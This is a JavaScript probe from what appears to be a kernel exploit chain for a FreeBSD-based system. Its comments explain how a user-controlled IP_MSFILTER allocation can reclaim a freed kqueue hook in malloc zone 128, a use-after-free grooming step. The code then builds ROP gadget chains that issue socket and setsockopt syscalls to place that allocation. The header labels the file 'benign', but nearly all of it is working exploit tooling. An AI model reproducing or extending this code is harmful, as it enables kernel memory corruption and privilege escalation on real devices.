// probe102 — IPv4 IP_MSFILTER reachability/persistence (benign, corrected).
//
// The kqueue EVFILT -15 hook is malloc(0x68) -> malloc zone 128 (sizes round
// up to 16 then to the next power-of-two zone). IP_MSFILTER with one source
// allocates numsrc*0x80 = 128 bytes in the same zone, fully user-controlled.
// That makes it a controlled reclaim candidate for the freed hook.
//
// 14.00 handler 0xffffffff80b1d730 copies a 0x98-byte option struct:
//   +0x00 u32 ifindex        (validated with if_get)
//   +0x04 u32 fmode          (1 = INCLUDE, 2 = EXCLUDE)   [__msfilterreq]
//   +0x08 u32 numsrc         (<= 0x80)
//   +0x0c u32 unused
//   +0x10 sockaddr_in group  (len 0x10, family 2, multicast addr)
//   +0x90 void *slist        (user pointer to numsrc 128-byte sockaddr_storage)
// It copyins numsrc*0x80 bytes from the slist pointer into the kss malloc.
//
// FreeBSD 11.4: IP_MSFILTER = 74 (not 41); struct __msfilterreq is 0x98.
// This probe checks: join one source -> duplicate -> leave-all (numsrc=0).
// A 0 on the join means the kss is allocated and kept, i.e. a persistent fake
// hook can sit at the freed hook's address.
const P102_IFINDEX = 1;
const P102_GROUP = 0x010000e0; // 224.0.0.1, network order
const P102_SRC = 0x0100007f; // 127.0.0.1, network order
const P102_OPTLEN = 0x98;

function poc_run() {
  const b = Number(native_context.targets.errno_fn) - OFFSETS.lk_errno;
  const t = native_context.targets;
  const backing = native_context.stage.backing;
  const SOCK = b + 0x1bb10; // syscall 97
  const MOV_EDI = native_context.module + 0x25b5a51; // mov edi,[rdi]; ret

  // One 128-byte source entry (becomes the kss contents).
  const src = malloc(128);
  for (let i = 0; i < 128; i++) write8(src + i, 0);
  write8(src, 0x10); // sin_len
  write8(src + 1, 2); // AF_INET
  write16(src + 2, 0); // port
  write32(src + 4, P102_SRC);

  const msfJoin = malloc(P102_OPTLEN);
  for (let i = 0; i < P102_OPTLEN; i++) write8(msfJoin + i, 0);
  write32(msfJoin, P102_IFINDEX);
  write32(msfJoin + 4, 1); // MCAST_INCLUDE
  write32(msfJoin + 8, 1); // numsrc
  write8(msfJoin + 0x10, 0x10);
  write8(msfJoin + 0x11, 2);
  write16(msfJoin + 0x12, 0);
  write32(msfJoin + 0x14, P102_GROUP);
  write64(msfJoin + 0x90, src);

  const msfLeave = malloc(P102_OPTLEN);
  for (let i = 0; i < P102_OPTLEN; i++) write8(msfLeave + i, 0);
  write32(msfLeave, P102_IFINDEX);
  write32(msfLeave + 4, 1);
  write32(msfLeave + 8, 0); // numsrc = 0 -> leave all
  write8(msfLeave + 0x10, 0x10);
  write8(msfLeave + 0x11, 2);
  write16(msfLeave + 0x12, 0);
  write32(msfLeave + 0x14, P102_GROUP);

  const calls = [];
  const nextSlot = () => backing + RESULT_OFF + (calls.length + 1) * 8;

  const sockSlot = (() => {
    const slot = nextSlot();
    calls.push({ address: SOCK, args: [2, 2, 0], tag: 'sock4' });
    return slot;
  })();

  const rawSetsockopt = (change, tag) => {
    const self = nextSlot();
    calls.push({
      raw: [
        t.pop_rax, 105,
        t.pop_rdi, sockSlot,
        MOV_EDI,
        t.pop_rsi, 0, // level IPPROTO_IP
        t.pop_rdx, 0x80004a, // IP_MSFILTER (74) | bit 23
        t.pop_rcx, change,
        t.pop_r8, P102_OPTLEN,
        t.pop_r9, 0,
        t.syscall_wrapper,
        t.pop_rdi, self,
        t.store_rax,
      ],
      tag,
    });
  };

  rawSetsockopt(msfJoin, 'msf_join');
  rawSetsockopt(msfJoin, 'msf_dup');
  rawSetsockopt(msfLeave, 'msf_leave');
  calls.push({ address: t.errno_fn, args: [], tag: 'errno' });

  globalThis.PROBE_OUTPUTS = [];
  return calls;
}
